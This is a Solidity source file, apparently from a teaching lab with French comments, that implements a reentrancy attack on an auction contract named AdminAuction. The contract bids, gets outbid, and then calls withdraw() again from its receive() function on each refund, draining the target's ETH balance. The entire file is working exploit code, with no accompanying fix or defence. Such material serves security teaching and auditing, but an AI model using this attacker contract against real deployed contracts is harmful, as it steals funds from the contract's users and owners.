// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Interface minimale : les fonctions de AdminAuction dont l'attaquant a besoin.
interface IAdminAuction {
    function bid(uint256 id) external payable;
    function withdraw() external;
    function pendingReturns(address account) external view returns (uint256);
}

/// @notice Contrat de laboratoire : un enchérisseur perdant se fait rembourser plusieurs fois.
contract ReentrancyAttacker {
    IAdminAuction public immutable target;
    address public immutable owner;
    uint256 public refundAmount;
    uint256 public reentryCount;

    constructor(IAdminAuction _target) {
        target = _target;
        owner = msg.sender;
    }

    // 1. L'attaquant mise via ce contrat (il devient highestBidder).
    function placeBid(uint256 auctionId) external payable {
        require(msg.sender == owner, "Reserve au proprietaire");
        target.bid{value: msg.value}(auctionId);
    }

    // 2. Une fois surencheri (donc credite dans pendingReturns), on declenche l'attaque.
    function attack() external {
        require(msg.sender == owner, "Reserve au proprietaire");
        refundAmount = target.pendingReturns(address(this));
        require(refundAmount > 0, "Aucun credit");
        target.withdraw();
    }

    // 3. Appele a chaque fois que la cible nous envoie de l'ETH : on rappelle withdraw().
    receive() external payable {
        if (address(target).balance >= refundAmount) {
            reentryCount++;
            target.withdraw();
        }
    }
}
